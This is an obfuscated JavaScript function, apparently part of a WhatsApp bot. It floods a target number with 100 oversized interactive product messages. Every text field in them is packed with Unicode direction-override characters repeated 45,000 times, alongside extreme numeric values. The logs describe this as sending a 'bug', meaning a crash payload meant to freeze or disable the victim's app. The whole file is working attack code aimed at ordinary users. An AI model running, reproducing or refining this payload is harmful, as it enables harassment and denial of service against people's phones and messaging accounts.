
    async function _0x54ca89(_0x1ecf17) {
      const _0x5745b9 = 100;
      console.log("proses send bug");
      for (let _0x4e7597 = 0; _0x4e7597 < _0x5745b9; _0x4e7597++) {
        const _0x15bcda = "â€Žâ€â€®â€­".repeat(45000);
        let _0x37aa87 = {
          viewOnceMessage: {
            message: {
              interactiveMessage: {
                header: {
                  title: _0x15bcda,
                  hasMediaAttachment: true,
                  productMessage: {
                    product: {
                      productImage: {
                        url: "https://mmg.whatsapp.net/v/t62.7118-24/31444557_1338604753594000_2715093556515569429_n.enc"
                      },
                      productId: "99999999",
                      title: _0x15bcda,
                      description: _0x15bcda,
                      currencyCode: "IDR",
                      priceAmount1000: "999999999999",
                      retailerId: _0x15bcda,
                      productImageCount: 999
                    },
                    businessOwnerJid: _0x1ecf17
                  }
                },
                body: {
                  text: _0x15bcda
                },
                footer: {
                  text: _0x15bcda
                },
                nativeFlowMessage: {
                  buttons: [{
                    name: "single_select",
                    buttonParamsJson: JSON.stringify({
                      title: " ",
                      sections: [{
                        title: _0x15bcda,
                        rows: Array(10).fill({
                          title: " ",
                          rowId: "fc_id"
                        })
                      }]
                    })
                  }],
                  messageVersion: 4
                },
                contextInfo: {
                  mentionedJid: [_0x1ecf17],
                  forwardingScore: 2147483647,
                  isForwarded: true,
                  externalAdReply: {
                    title: _0x15bcda,
                    body: _0x15bcda,
                    mediaType: 2,
                    thumbnail: Buffer.alloc(0),
                    renderLargerThumbnail: true,
                    sourceUrl: " "
                  }
                }
              }
            }
          }
        };
        await _0x12c34f.relayMessage(_0x1ecf17, _0x37aa87, {
          messageId: "NZ-ANDRO-" + crypto.randomBytes(8).toString("hex").toUpperCase(),
          participant: {
            jid: _0x1ecf17
          }
        }).catch(() => {});
        console.log("succes send bug");
        if (_0x4e7597 % 5 === 0) {
          await new Promise(_0x11df0a => setTimeout(_0x11df0a, 200));
        }
      }
      console.log("proses send bug selesai");
    }
